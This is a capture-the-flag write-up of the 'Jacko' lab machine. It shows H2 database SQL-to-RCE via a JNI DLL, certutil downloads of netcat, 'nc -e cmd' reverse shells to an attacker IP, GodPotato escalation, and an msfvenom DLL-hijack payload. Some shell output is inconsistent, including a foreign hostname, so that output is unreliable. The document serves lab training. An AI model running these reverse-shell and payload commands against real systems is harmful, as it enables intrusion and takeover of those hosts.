# Jacko

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.207.66
```

Open ports discovered:

- **80** — HTTP (Microsoft IIS httpd 10.0)
  - Additional webpages:
    - http://192.168.207.66/html/main.html
    - http://192.168.207.66/javadoc/
- **135** — MSRPC (Microsoft Windows RPC)
  - `192.168.207.66 is 64-bit`
- **139** — NetBIOS SSN (Microsoft Windows netbios-ssn)
  - Could not establish null session: STATUS_ACCESS_DENIED
  - Could not establish guest session: STATUS_LOGON_FAILURE
- **445** — SMB
- **5040**
- **7680**
- **8082** — HTTP (H2 database http console)
- **9092**
- **49664**
- **49665**
- **49666**
- **49667**
- **49668**
- **49669**

Explored `http://192.168.207.66`, which redirected to `http://192.168.207.66/html/main.html` — the page was running the H2 Database Engine.

Searched online for ways to retrieve the H2 Database Engine version number:

```
Run either of the following queries in the H2 Console or any connected SQL client:
SELECT H2VERSION();

(In older versions of H2, you may need to use SELECT H2VERSION() FROM DUAL;)
Alternatively, you can check the system settings table:
SELECT VALUE FROM INFORMATION_SCHEMA.SETTINGS WHERE NAME = 'info.VERSION';
```

Explored `http://192.168.207.66:8082` and connected with the default settings (`SA` user). The console page allowed SQL commands to be run, and the left side of the webpage showed the `SA` and `Admin` users.

Retrieved the H2 Database Engine version:

```
SELECT H2VERSION();
1.4.199
```

Searched online for vulnerabilities affecting H2 Database Engine version 1.4.199:

- Found that it is vulnerable to authenticated RCE via SQL.
  - By design in `1.4.x`, authenticated users with administrative privileges (note that H2 1.4.199 defaults to user `sa` with an empty password in many setups) can execute arbitrary OS commands by creating Java aliases (`CREATE ALIAS`) or loading native libraries via JNI (`System.load`).
- Found a PoC script: https://www.exploit-db.com/exploits/49384

Followed the PoC script to execute `whoami`:

```
-- Write native library
SELECT CSVWRITE('C:\Windows\Temp\JNIScriptEngine.dll', CONCAT('SELECT NULL "', CHAR(0x4d),CHAR(0x5a),CHAR(0x90),CHAR(0x00),CHAR(0x03),CHAR(0x00),CHAR(0x00)...'ISO-8859-1', '', '', '', '', '');

-- Load native library
CREATE ALIAS IF NOT EXISTS System_load FOR "java.lang.System.load";
CALL System_load('C:\Windows\Temp\JNIScriptEngine.dll');

-- Evaluate script
CREATE ALIAS IF NOT EXISTS JNIScriptEngine_eval FOR "JNIScriptEngine.eval";
CALL JNIScriptEngine_eval('new java.util.Scanner(java.lang.Runtime.getRuntime().exec("whoami").getInputStream()).useDelimiter("\\Z").next()');
jacko\tony
```

Modified the script to spawn a reverse shell and caught the shell with `penelope`:

```
CALL JNIScriptEngine_eval('new java.util.Scanner(java.lang.Runtime.getRuntime().exec("certutil -urlcache -split -f http://192.168.45.208:9001/windows/shells/nc64.exe C:\\Users\\tony\\nc.exe").getInputStream()).useDelimiter("\\Z").next()');
CALL JNIScriptEngine_eval('new java.util.Scanner(java.lang.Runtime.getRuntime().exec("C:\\Users\\tony\\nc.exe 192.168.45.208 4444 -e cmd").getInputStream()).useDelimiter("\\Z").next()');

# penelope
C:\Program Files (x86)\H2\service>whoami
'whoami' is not recognized as an internal or external command,
operable program or batch file.
```

- Unable to run `whoami` in this reverse shell for some reason.

Checked the `PATH` environment variable:

```
C:\Users\tony\Desktop>echo %PATH%
C:\Users\tony\AppData\Local\Microsoft\WindowsApps;
```

- `C:\Windows\System32` is not in `PATH`.

Added `C:\Windows\System32` to `PATH`:

```
C:\Users\tony\Desktop>set PATH=%PATH%;C:\Windows\System32
C:\Users\tony\Desktop>echo %PATH%
C:\Users\tony\AppData\Local\Microsoft\WindowsApps;;C:\Windows\System32

C:\Users\tony\Desktop>whoami
jacko\tony
```

Retrieved the `local.txt` flag:

```
C:\Program Files (x86)\H2\service>cd C:\Users\tony\Desktop
C:\Users\tony\Desktop>type local.txt
ca94499dac8c9591efeaf6c52bced69a
```

## Privilege escalation

Checked the current user privileges:

```
C:\Users\tony\Desktop>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeShutdownPrivilege           Shut down the system                      Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
SeTimeZonePrivilege           Change the time zone                      Disabled
```

Used GodPotato and caught the privileged shell with `penelope`:

```
C:\Users\tony\Desktop>dir C:\Windows\Microsoft.NET\Framework\
...
12/15/2026  07:59 PM    <DIR>          v4.0.30319

C:\Users\tony\Desktop>certutil -urlcache -split -f http://192.168.45.208:9001/windows/privesc/GodPotato-NET4.exe GodPotato.exe

C:\Users\tony\Desktop>GodPotato.exe -cmd "C:\Users\tony\nc.exe 192.168.45.208 4444 -e cmd.exe"

# penelope
C:\Windows\system32>whoami
C:\Users\Administrator\Desktop>echo %USERNAME%
CRAFT$
```

- `whoami` and `echo %USERNAME%` appeared to return an empty username.

Retrieved the `proof.txt` flag:

```
C:\Windows\system32>cd C:/Users/Administrator/Desktop
C:\Users\Administrator\Desktop>type proof.txt
8be86ec759f9de71c4d06e8941a7dad9
```

### Alternative Privilege Escalation — PaperStream IP DLL hijack

The PaperStream IP application installed on the target is vulnerable to a DLL hijack (EDB-49382). A reverse-shell DLL is generated with `msfvenom` and served over HTTP together with the `49382.ps1` exploit script. Both files are downloaded onto the target with PowerShell's `iwr`, and running the script triggers the hijack to return a reverse shell as `NT AUTHORITY\SYSTEM`.

```
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.45.208 LPORT=8082 -f dll > exploit.dll
```

```
C:\Windows\System32\WindowsPowershell\v1.0\powershell.exe -ep bypass
iwr -uri http://192.168.45.208/49382.ps1 -o C:\temp\49382.ps1
iwr -uri http://192.168.45.208/exploit.dll -o C:\temp\exploit.dll
.\49382.ps1
```

```
sudo nc -lvnp 8082
```

Credit: [dsec — Jacko -- Proving Grounds](https://dsec.blog/jacko-pg/)
